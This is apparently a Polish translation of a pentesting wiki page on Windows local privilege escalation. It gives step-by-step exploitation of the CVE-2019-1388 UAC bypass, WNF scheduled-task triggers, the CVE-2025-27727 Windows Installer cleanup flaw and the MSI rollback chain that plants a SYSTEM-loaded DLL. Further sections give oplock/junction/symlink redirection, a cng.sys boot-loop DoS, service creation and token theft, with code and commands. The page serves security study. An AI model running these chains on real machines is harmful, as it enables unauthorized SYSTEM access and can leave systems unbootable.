## <span class="translation-source-anchor" id="od-użytkownika-o-niskich-uprawnieniach-do-ntauthority-system-cve-2019-1388--uac-bypass"></span><span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Od użytkownika o niskich uprawnieniach do NT\AUTHORITY SYSTEM (CVE-2019-1388) / Obejście UAC

Jeśli masz dostęp do interfejsu graficznego (przez konsolę lub RDP) i UAC jest włączone, w niektórych wersjach Microsoft Windows można uruchomić terminal lub dowolny inny proces jako „NT\AUTHORITY SYSTEM” z konta użytkownika bez podwyższonych uprawnień.

Pozwala to jednocześnie podnieść uprawnienia i obejść UAC przy użyciu tej samej luki. Ponadto nie trzeba niczego instalować, a plik binarny używany podczas tego procesu jest podpisany i wydany przez Microsoft.

Niektóre systemy, których dotyczy ta luka, to:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Aby wykorzystać tę podatność, należy wykonać następujące kroki:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Wszystkie niezbędne pliki i informacje znajdują się w następującym repozytorium GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="od-poziomu-administratora-medium-do-high-integrity-level--uac-bypass"></span><span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Od administratora o średnim poziomie integralności do wysokiego poziomu integralności / obejście UAC

Przeczytaj to, aby **dowiedzieć się więcej o poziomach integralności**:


{{#ref}}
integrity-levels.md
{{#endref}}

Następnie **przeczytaj to, aby dowiedzieć się więcej o UAC i sposobach jego obejścia:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="przekierowanie-katalogu-upload-do-katalogu-udostępnianego-przez-serwer"></span><span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Przekierowanie katalogu przesyłania do katalogu udostępnianego za pomocą punktu połączenia

Aplikacja może utworzyć podkatalog przesyłania o przewidywalnej nazwie, zapisać w nim plik pod nazwą podaną przez wywołującego, a następnie przetworzyć ten plik. Jeśli użytkownik z niskimi uprawnieniami może usunąć ten podkatalog i zastąpić go punktem połączenia NTFS przed zapisem po stronie serwera, zapis może zostać przekierowany przez punkt połączenia do katalogu udostępnianego przez serwer WWW. Umieszczony tam skrypt może działać z tożsamością usługi WWW, jeśli serwer wykonuje pliki tego typu. Jest to granica umożliwiająca zapis w dowolnym miejscu, specyficzna dla danej aplikacji; sam katalog przesyłania z prawem zapisu lub istniejący punkt połączenia nie dowodzą, że można ją przekroczyć.

Sprawdź dokładnie sposób konstruowania ścieżki i moment zapisu w procedurze obsługi przesyłania, efektywne uprawnienia użytkownika do usunięcia i utworzenia podkatalogu, efektywne listy ACL katalogu docelowego, to, czy proces zapisujący podąża za punktami ponownej analizy, oraz to, czy serwer WWW wykonuje pliki w katalogu docelowym. Osobno potwierdź tożsamość procesu zapisującego i procesu serwera WWW. Pasywna inwentaryzacja może ujawnić listy ACL katalogów i metadane punktów ponownej analizy, ale nie pozwala ustalić zachowania procedury obsługi ani tego, czy w przyszłości dojdzie do podmiany katalogu na punkt połączenia. Jeśli kod zostanie wykonany na koncie usługi, sprawdź **rzeczywisty token procesu**, zanim rozważysz jakąkolwiek odrębną ścieżkę wykorzystania uprawnień tokenu.

## <span class="translation-source-anchor" id="wyzwalane-przez-wnf-czyszczenie-uprzywilejowanego-zaplanowanego-zadania"></span><span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Czyszczenie przez uprzywilejowane zadanie harmonogramu wyzwalane przez WNF

Zaplanowane zadanie, które zabrania ręcznego uruchamiania, może mimo to udostępniać wyzwalacz dostępny dla użytkownika bez podwyższonych uprawnień. Podczas audytu uprzywilejowanego zadania wyeksportuj jego plik XML i sprawdź **wszystkie** wyzwalacze, a także listę DACL zadania, podmiot zabezpieczeń i akcję. W szczególności `WnfStateChangeTrigger` wskazuje stan Windows Notification Facility (WNF); jeśli ten stan, objęty mechanizmem kontroli dostępu, pozwala bieżącemu użytkownikowi opublikować aktualizację, użytkownik może pośrednio uruchomić zadanie z jego skonfigurowaną tożsamością mimo `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Na przykład zadanie Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` działało jako SYSTEM, przyjmowało od zwykłego użytkownika aktualizacje stanu WNF `7508BCA32C079E41`, a następnie sprawdzało `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` nawet wtedy, gdy Recall było wyłączone.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Aby sprawdzić, czy obiekt jest osiągalny, odszukaj `ZwUpdateWnfStateData` na podstawie `ntdll.dll`, prześlij pustą aktualizację dla ośmiobajtowej nazwy stanu i zestaw kod zwrotny z danymi o ostatnim uruchomieniu zadania lub aktywnością w Procmon. Poniższy uproszczony kod testowy używa sekwencji bajtów z przykładu zadania Recall; zastąp ją bajtami wyeksportowanymi dla testowanego zadania.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="przekształcanie-rekurencyjnego-czyszczenia-w-uprzywilejowane-usuwanie"></span><span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Przekształcenie rekursywnego czyszczenia w usuwanie z podwyższonymi uprawnieniami

Przydatnym mechanizmem nie jest sam wyzwalacz, lecz procedura czyszczenia działająca z podwyższonymi uprawnieniami, która przyjmuje katalog kontrolowany przez atakującego. Prześledź operację od wyliczania do końcowej modyfikacji: wykrywanie profili i sesji, wybieranie elementów podrzędnych za pomocą symboli wieloznacznych, `SHCreateItemFromParsingName` oraz `IFileOperation::DeleteItem` to wyraźne oznaki, że wcześniej sprawdzona ścieżka zostanie później przetworzona rekursywnie. Jeśli elementy potomne nie są otwierane względem zaufanych uchwytów katalogów i weryfikowane przed usunięciem, atakujący może zmienić sposób rozstrzygania ścieżki między wyliczeniem a użyciem.<sup>[[43]](#references)</sup>

Połącz wyzwalacz WNF z [podmianą wykorzystującą oplock, junction i dowiązanie symboliczne Object Manager](#from-folder-contents-delete-to-system-eop) opisaną poniżej: oplock wstrzymuje procedurę czyszczenia po wybraniu prawidłowego elementu podrzędnego, a zapisywalny katalog nadrzędny zostaje podmieniony. Gdy uprzywilejowana operacja usuwania zostaje wznowiona, jej ścieżka prowadzi przez `\RPC Control` do chronionego celu. W łańcuchu ataku na Recall doprowadziło to do usunięcia przez SYSTEM elementu `C:\Config.Msi`, wymaganego przez udokumentowaną technikę wycofywania zmian MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="zagnieżdżone-elementy-potomne-omijają-płytkie-poprawki-dotyczące-reparse-point"></span><span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Zagnieżdżone elementy potomne omijają powierzchowne poprawki dotyczące punktów ponownej analizy

Sprawdzenie wyłącznie katalogu głównego kontrolowanego przez atakującego i jego bezpośredniego elementu podrzędnego nie zabezpiecza rekursywnego usuwania opartego na ścieżkach. Pozostaw te sprawdzane obiekty prawidłowe, a podmianę wykorzystującą junction i oplock przenieś do kolejnego elementu podrzędnego pod nimi; `IFileOperation::DeleteItem` ostatecznie dociera do niezweryfikowanego elementu potomnego i podąża do jego nowego celu. Przyczyną CVE-2026-20941 była właśnie taka niekompletna poprawka: po pierwszej poprawce Recall weryfikowano `UKP` i katalog o nazwie w formacie GUID, ale zachowano starą operację rekursywnego usuwania.<sup>[[43]](#references)</sup>

Bezpieczny wzorzec polega na otwieraniu **każdego elementu potomnego** względem uchwytu do już zaufanego katalogu, uzyskaniu i zweryfikowaniu ostatecznej ścieżki lub obiektu po rozstrzygnięciu oraz zastosowaniu dyspozycji usunięcia do tego zweryfikowanego uchwytu. Nie sprawdzaj prefiksu tylko po to, by następnie wrócić do rekursywnego usuwania opartego na ścieżkach. Podczas przeglądu poprawki sprawdź też struktury w rzeczywistym miejscu wywołania: w tym przypadku inspekcja `OBJECT_ATTRIBUTES` w czasie działania przy `NtCreateFile` wykazała niepustą wartość `RootDirectory` i względną nazwę `{GUID}\\secure_file.lock`, co obaliło mylący wynik dekompilatora sugerujący drugi mechanizm `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="od-dowolnego-usuwaniaprzenoszeniazmiany-nazwy-folderu-do-system-eop"></span><span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Od dowolnego usuwania, przenoszenia lub zmiany nazwy folderu do podniesienia uprawnień do SYSTEM

Technikę opisano [**w tym wpisie na blogu**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks), a kod exploita jest [**dostępny tutaj**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Atak zasadniczo polega na wykorzystaniu funkcji wycofywania zmian Instalatora Windows do zastąpienia prawidłowych plików złośliwymi podczas odinstalowywania. W tym celu atakujący musi utworzyć **złośliwy instalator MSI**, który posłuży do przejęcia folderu `C:\Config.Msi`. Instalator Windows użyje później tego folderu do przechowywania plików służących do wycofywania zmian podczas odinstalowywania innych pakietów MSI; pliki te zostaną wcześniej zmodyfikowane tak, aby zawierały złośliwy ładunek.

### <span class="translation-source-anchor" id="wstrzyknięcie-ścieżki-czyszczenia-com-windows-installer-cve-2025-27727"></span><span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Wstrzyknięcie ścieżki czyszczenia przez COM Instalatora Windows (CVE-2025-27727)

Klient o niskich uprawnieniach może uzyskać dostęp do usługi `msiexec.exe` działającej jako SYSTEM przez obiekt COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Inżynieria wsteczna pozwoliła zidentyfikować odpowiednie wywołania `IMsiServer`: `MsiBeginTransactionW` pod przesunięciem `0xA0` w tablicy vtable, `SetEEUIDirectoryAndFilter` pod `0xC8` oraz `CleanupTempPackages` pod `0x50`. Te nazwy i przesunięcia ustalono metodą inżynierii wstecznej i mogą się różnić między kompilacjami.<sup>[[41]](#references)</sup>

W przypadku użytkownika bez uprawnień administratora `SetEEUIDirectoryAndFilter` podszywa się pod wywołującego tylko podczas otwierania podanej ścieżki z użyciem `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` i `FILE_FLAG_OPEN_REPARSE_POINT`. Dowodzi to, że wywołujący może usunąć katalog, i pozwala uniknąć podążenia za punktem ponownej analizy, ale **nie** wiąże sprawdzonego obiektu pliku z późniejszym czyszczeniem ani nie dowodzi, że utworzył go Instalator Windows.<sup>[[41]](#references)</sup>

Po `MsiBeginTransactionW` wywołanie `SetEEUIDirectoryAndFilter` planuje przetworzenie ścieżki jako folderu niezależnie od argumentu filtra podanego przez wywołującego. Usługa zapisuje wartość `REG_DWORD` pod `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: nazwą wartości jest ścieżka kontrolowana przez wywołującego, a dane `0x00000002` są flagą folderu. Następnie `CleanupTempPackages(NULL, FALSE)` przechodzi bezpośrednio do czyszczenia. Działający z podwyższonymi uprawnieniami proces roboczy wylicza wartości rejestru i przekazuje wpisy folderów do rekursywnej operacji `FDeleteFolder` bez sprawdzania pochodzenia ścieżki. Jeśli zwykłe usunięcie się nie powiedzie, kod wywołuje również `LockdownPath`, usuwa atrybuty pliku i ponawia próbę.<sup>[[41]](#references)</sup>

Minimalna sekwencja wywołań odtworzona na podstawie `msi.dll` to:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Przydatnym mechanizmem jest ponowne wykorzystanie ścieżki, a nie przekierowanie przez punkt połączenia. Zarejestruj utworzony przez atakującego `C:\Config.Msi`, usuń go, a następnie pozwól, by Instalator Windows odtworzył później tę samą ścieżkę z chronionymi danymi wycofywania zmian. Mechanizm czyszczenia ufa nieaktualnej nazwie `TempPackages` i usuwa nowy katalog jako SYSTEM. Pozwala to ominąć zamierzoną granicę ochronną zapewnianą przez `FILE_FLAG_OPEN_REPARSE_POINT` oraz mechanizm ograniczający zaufanie do przekierowań, ponieważ nie jest wymagany punkt ponownej analizy.<sup>[[41]](#references)</sup>

Ten mechanizm usuwania pasuje do opisanego poniżej łańcucha wycofywania zmian: zachowaj osobny rekord `Installer\Folders`, usuń chroniony `C:\Config.Msi`, odtwórz go z pustą listą DACL i zachowaj uchwyt z uprawnieniem `WRITE_DAC`, uzyskany zanim instalator zaostrzy DACL. Otwarty wcześniej uchwyt pozwala przywrócić liberalną listę DACL za pomocą `NtSetSecurityObject`, po czym wygenerowany `.rbs` można podmienić przed wznowieniem wycofywania zmian.<sup>[[41]](#references)</sup>

Microsoft naprawił tę ścieżkę, uniemożliwiając `CMsiTransaction::SetEEUIDirectoryAndFilter` wywołanie `ScheduleFileOrFolderDelete`, gdy nowa flaga funkcji jest włączona. Wywołanie COM nadal może zakończyć się powodzeniem, ale nie umieszcza już ścieżki kontrolowanej przez atakującego w `TempPackages`. Zastosuj aktualizacje zabezpieczeń systemu Windows z kwietnia 2025 r., zamiast traktować pomyślny wynik metody jako test obecności poprawki.<sup>[[41]](#references)[[42]](#references)</sup>

Podsumowanie techniki wygląda następująco:

1. **Etap 1 – Przygotowanie do przejęcia (pozostaw `C:\Config.Msi` pusty)**

- Krok 1: Zainstaluj MSI
    - Utwórz `.msi`, który instaluje nieszkodliwy plik (np. `dummy.txt`) w folderze z możliwością zapisu (`TARGETDIR`).
    - Oznacz instalator jako **„zgodny z UAC”**, aby mógł go uruchomić **użytkownik bez uprawnień administratora**.
    - Po instalacji pozostaw otwarty **uchwyt** do pliku.

- Krok 2: Rozpocznij odinstalowywanie
    - Odinstaluj ten sam `.msi`.
    - Proces odinstalowywania zaczyna przenosić pliki do `C:\Config.Msi` i zmieniać ich nazwy na pliki `.rbf` (kopie zapasowe do wycofania zmian).
    - **Sprawdzaj cyklicznie stan otwartego uchwytu do pliku** za pomocą `GetFinalPathNameByHandle`, aby wykryć, kiedy plik stanie się `C:\Config.Msi\<random>.rbf`.

- Krok 3: Własna synchronizacja
    - `.msi` zawiera **niestandardową akcję odinstalowywania (`SyncOnRbfWritten`)**, która:
        - Sygnalizuje, że zapisano `.rbf`.
        - Następnie **czeka** na inne zdarzenie przed kontynuowaniem odinstalowywania.

- Krok 4: Zablokuj usunięcie `.rbf`
    - Po otrzymaniu sygnału **otwórz plik `.rbf`** bez `FILE_SHARE_DELETE` — to **uniemożliwi jego usunięcie**.
    - Następnie **odeślij sygnał**, aby odinstalowywanie mogło się zakończyć.
    - Instalator Windows nie zdoła usunąć `.rbf`, a ponieważ nie będzie mógł usunąć całej zawartości, **`C:\Config.Msi` nie zostanie usunięty**.

- Krok 5: Ręcznie usuń `.rbf`
    - Ty (atakujący) ręcznie usuwasz plik `.rbf`.
    - Teraz **`C:\Config.Msi` jest pusty** i gotowy do przejęcia.

> W tym momencie **wykorzystaj podatność umożliwiającą usunięcie dowolnego folderu z uprawnieniami SYSTEM**, aby usunąć `C:\Config.Msi`.

2. **Etap 2 – Zastąpienie skryptów wycofywania zmian złośliwymi skryptami**

- Krok 6: Odtwórz `C:\Config.Msi` ze słabymi listami ACL
    - Samodzielnie odtwórz folder `C:\Config.Msi`.
    - Ustaw **słabe listy DACL** (np. Everyone:F) i **pozostaw otwarty uchwyt** z uprawnieniem `WRITE_DAC`.

- Krok 7: Uruchom kolejną instalację
    - Ponownie zainstaluj `.msi`, używając:
        - `TARGETDIR`: Lokalizacja z możliwością zapisu.
        - `ERROROUT`: Zmienna wymuszająca błąd.
    - Ta instalacja posłuży do ponownego wywołania **wycofania zmian**, podczas którego odczytane zostaną `.rbs` i `.rbf`.

- Krok 8: Monitoruj pojawienie się `.rbs`
    - Użyj `ReadDirectoryChangesW` do monitorowania `C:\Config.Msi`, aż pojawi się nowy `.rbs`.
    - Zapisz nazwę tego pliku.

- Krok 9: Zsynchronizuj działania przed wycofaniem zmian
    - `.msi` zawiera **niestandardową akcję instalacji (`SyncBeforeRollback`)**, która:
        - Sygnalizuje zdarzenie po utworzeniu `.rbs`.
        - Następnie **czeka** przed kontynuowaniem.

- Krok 10: Ponownie zastosuj słabą listę ACL
    - Po otrzymaniu zdarzenia `.rbs created`:
        - Instalator Windows **ponownie stosuje restrykcyjne listy ACL** do `C:\Config.Msi`.
        - Ponieważ jednak nadal masz uchwyt z uprawnieniem `WRITE_DAC`, możesz **ponownie zastosować słabe listy ACL**.

> Listy ACL są **egzekwowane tylko podczas otwierania uchwytu**, więc nadal możesz zapisywać dane w folderze.

- Krok 11: Umieść fałszywe `.rbs` i `.rbf`
    - Nadpisz plik `.rbs` **fałszywym skryptem wycofywania zmian**, który poleci systemowi Windows:
        - Przywrócić twój plik `.rbf` (złośliwą bibliotekę DLL) do **uprzywilejowanej lokalizacji** (np. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Umieść fałszywy `.rbf` zawierający **złośliwą bibliotekę DLL z payloadem wykonywanym na poziomie SYSTEM**.

- Krok 12: Wywołaj wycofanie zmian
    - Zasygnalizuj zdarzenie synchronizacji, aby instalator wznowił działanie.
    - **Niestandardowa akcja typu 19 (`ErrorOut`)** jest skonfigurowana tak, aby **celowo spowodować niepowodzenie instalacji** w znanym momencie.
    - To powoduje **rozpoczęcie wycofywania zmian**.

- Krok 13: SYSTEM instaluje twoją bibliotekę DLL
    - Instalator Windows:
        - Odczytuje twój złośliwy `.rbs`.
        - Kopiuje twoją bibliotekę DLL `.rbf` do lokalizacji docelowej.
    - Twoja **złośliwa biblioteka DLL znajduje się teraz w ścieżce, z której SYSTEM ładuje biblioteki**.

- Ostatni krok: Wykonaj kod jako SYSTEM
    - Uruchom zaufany **program automatycznie podnoszący uprawnienia** (np. `osk.exe`), który ładuje przejętą przez ciebie bibliotekę DLL.
    - **I gotowe**: Twój kod zostaje wykonany **jako SYSTEM**.


### <span class="translation-source-anchor" id="od-usuwaniaprzenoszeniazmiany-nazw-dowolnych-plików-do-system-eop"></span><span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Od możliwości usunięcia/przeniesienia/zmiany nazwy dowolnego pliku do podniesienia uprawnień do SYSTEM

Główna technika wycofywania zmian MSI (poprzednia) zakłada, że możesz usunąć **cały folder** (np. `C:\Config.Msi`). Ale co, jeśli twoja podatność pozwala jedynie na **usunięcie dowolnego pliku** ?

Możesz wykorzystać **wewnętrzne mechanizmy NTFS**: każdy folder ma ukryty alternatywny strumień danych o nazwie:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Ten strumień przechowuje **metadane indeksu** folderu.

Jeśli więc **usuniesz strumień `::$INDEX_ALLOCATION`** folderu, NTFS **usunie cały folder** z systemu plików.

Możesz to zrobić za pomocą standardowych interfejsów API do usuwania plików, takich jak:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Mimo że wywołujesz API do usuwania *plików*, **usuwa ono sam folder**.

### <span class="translation-source-anchor" id="od-usuwania-zawartości-folderu-do-system-eop"></span><span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Od usuwania zawartości folderu do podniesienia uprawnień do poziomu SYSTEM
A co, jeśli dostępny mechanizm nie pozwala usuwać dowolnych plików ani folderów, ale **pozwala usuwać *zawartość* folderu kontrolowanego przez atakującego**?

1. Krok 1: Przygotuj folder i plik jako przynętę
- Utwórz: `C:\temp\folder1`
- Wewnątrz niego: `C:\temp\folder1\file1.txt`

2. Krok 2: Załóż **oplock** na `file1.txt`
- Oplock **wstrzymuje wykonywanie**, gdy proces z podwyższonymi uprawnieniami próbuje usunąć `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Krok 3: Uruchom proces SYSTEM (np. `SilentCleanup`)
- Ten proces skanuje foldery (np. `%TEMP%`) i próbuje usunąć ich zawartość.
- Gdy dotrze do `file1.txt`, **wyzwala się oplock**, a sterowanie zostaje przekazane do Twojej funkcji zwrotnej.

4. Krok 4: W funkcji zwrotnej oplocka przekieruj usuwanie

- Opcja A: Przenieś `file1.txt` w inne miejsce
    - To opróżni `folder1` bez zwalniania oplocka.
    - Nie usuwaj bezpośrednio `file1.txt` — spowodowałoby to przedwczesne zwolnienie oplocka.

- Opcja B: Przekształć `folder1` w **punkt połączenia**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Opcja C: Utwórz **dowiązanie symboliczne** w `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> To działanie jest wymierzone w wewnętrzny strumień NTFS przechowujący metadane folderu — usunięcie tego strumienia powoduje usunięcie folderu.

5. Krok 5: Zwolnij oplock
- Proces SYSTEM kontynuuje działanie i próbuje usunąć `file1.txt`.
- Jednak teraz, ze względu na junction + symlink, w rzeczywistości usuwa:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Wynik**: `C:\Config.Msi` zostaje usunięty przez SYSTEM.

### <span class="translation-source-anchor" id="od-utworzenia-dowolnego-folderu-do-trwałego-dos"></span><span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Od tworzenia dowolnego folderu do trwałego DoS

Wykorzystaj prymityw, który pozwala **utworzyć dowolny folder jako SYSTEM/admin** —  nawet jeśli **nie możesz zapisywać plików** ani **nadawać zbyt szerokich uprawnień**.

Utwórz **folder** (nie plik) o nazwie **krytycznego sterownika Windows**, np.:
```
C:\Windows\System32\cng.sys
```

- Ta ścieżka zwykle odpowiada sterownikowi działającemu w trybie jądra `cng.sys`.
- Jeśli **wcześniej utworzysz ją jako folder**, Windows nie zdoła załadować właściwego sterownika podczas rozruchu.
- Następnie Windows próbuje załadować `cng.sys` podczas rozruchu.
- Napotyka folder, **nie może odnaleźć właściwego sterownika** i **ulega awarii albo zatrzymuje rozruch**.
- **Nie ma mechanizmu awaryjnego** ani **możliwości odzyskania systemu** bez interwencji z zewnątrz (np. naprawy rozruchu lub dostępu do dysku).

### <span class="translation-source-anchor" id="od-uprzywilejowanych-ścieżek-logówkopii-zapasowych-i-symlinków-om-do-nadpisania-dowolnego-pliku--dos-podczas-uruchamiania"></span><span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Od uprzywilejowanych ścieżek logów i kopii zapasowych oraz dowiązań symbolicznych OM do nadpisania dowolnego pliku / DoS podczas rozruchu

Gdy **uprzywilejowana usługa** zapisuje logi lub eksportowane dane pod ścieżką odczytaną z **konfiguracji, którą można modyfikować**, przekieruj tę ścieżkę za pomocą **dowiązań symbolicznych Object Managera i punktów montowania NTFS**, aby zamienić uprzywilejowany zapis w nadpisanie dowolnego pliku (nawet **bez** uprawnienia SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Wymagania**
- Atakujący może modyfikować konfigurację przechowującą ścieżkę docelową (np. `%ProgramData%\...\.ini`).
- Możliwość utworzenia punktu montowania prowadzącego do `\RPC Control` oraz dowiązania symbolicznego OM do pliku (narzędzia Jamesa Forshawa [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Uprzywilejowana operacja zapisująca pod tą ścieżką (log, eksport, raport).

**Przykładowy ciąg działań**
1. Odczytaj konfigurację, aby ustalić docelową ścieżkę uprzywilejowanego logu, np. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` w `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Przekieruj ścieżkę bez uprawnień administratora:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Poczekaj, aż uprzywilejowany komponent zapisze log (np. administrator uruchomi „send test SMS”). Zapis trafi teraz do `C:\Windows\System32\cng.sys`.
4. Sprawdź nadpisany plik (za pomocą parsera plików heksadecymalnych/PE), aby potwierdzić jego uszkodzenie; ponowne uruchomienie zmusi Windows do załadowania sterownika ze zmodyfikowanej ścieżki → **DoS przez pętlę rozruchową**. Dotyczy to również dowolnego chronionego pliku, który uprzywilejowana usługa otworzy do zapisu.

> `cng.sys` jest zwykle ładowany z `C:\Windows\System32\drivers\cng.sys`, ale jeśli kopia istnieje w `C:\Windows\System32\cng.sys`, system może najpierw spróbować załadować ją stamtąd. Dzięki temu jest to niezawodny cel ataku DoS z użyciem uszkodzonych danych.



## <span class="translation-source-anchor" id="od-high-integrity-do-system"></span><span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Od wysokiej integralności do SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Nowa usługa**

Jeśli proces, w którym już działasz, ma wysoki poziom integralności, **uzyskanie uprawnień SYSTEM** może być łatwe — wystarczy **utworzyć i uruchomić nową usługę**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Tworząc plik wykonywalny usługi, upewnij się, że jest on poprawną usługą albo że wykona niezbędne działania wystarczająco szybko, ponieważ jeśli nie jest poprawną usługą, zostanie zakończony po 20 sekundach.

### AlwaysInstallElevated

Z procesu o wysokim poziomie integralności możesz spróbować **włączyć wpisy AlwaysInstallElevated w rejestrze** i **zainstalować** reverse shell za pomocą pakietu _**.msi**_.\
[Więcej informacji o odpowiednich kluczach rejestru i sposobie instalowania pakietu _.msi_ znajdziesz tutaj.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Od poziomu High i uprawnienia SeImpersonate do SYSTEM

**Możesz** [**znaleźć kod tutaj**](seimpersonate-from-high-to-system.md)**.**

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Od SeDebug i SeImpersonate do pełnych uprawnień tokena

Jeśli masz te uprawnienia tokena (prawdopodobnie znajdziesz je w procesie o wysokim poziomie integralności), dzięki uprawnieniu SeDebug będziesz w stanie **otworzyć niemal dowolny proces** (z wyjątkiem procesów chronionych), **skopiować token** tego procesu i utworzyć **dowolny proces z tym tokenem**.\
W tej technice zwykle **wybiera się proces działający jako SYSTEM ze wszystkimi uprawnieniami tokena** (_tak, istnieją procesy SYSTEM, które nie mają wszystkich uprawnień tokena_).\
**Możesz znaleźć** [**przykładowy kod wykorzystujący opisaną technikę tutaj**](sedebug-+-seimpersonate-copy-token.md)**.**

### <span class="translation-source-anchor" id="named-pipes"></span>**Potoki nazwane**

Meterpreter wykorzystuje tę technikę do eskalacji uprawnień w `getsystem`. Polega ona na **utworzeniu potoku, a następnie utworzeniu lub wykorzystaniu usługi, która zapisze dane w tym potoku**. Następnie **serwer**, który utworzył potok, dzięki uprawnieniu **`SeImpersonate`** będzie mógł **podszyć się pod posiadacza tokena** klienta potoku (usługi), uzyskując uprawnienia SYSTEM.\
Jeśli chcesz [**dowiedzieć się więcej o potokach nazwanych, przeczytaj ten materiał**](#named-pipe-client-impersonation).\
Jeśli chcesz zobaczyć przykład [**przejścia od wysokiego poziomu integralności do SYSTEM za pomocą potoków nazwanych, przeczytaj ten materiał**](from-high-integrity-to-system-with-name-pipes.md).

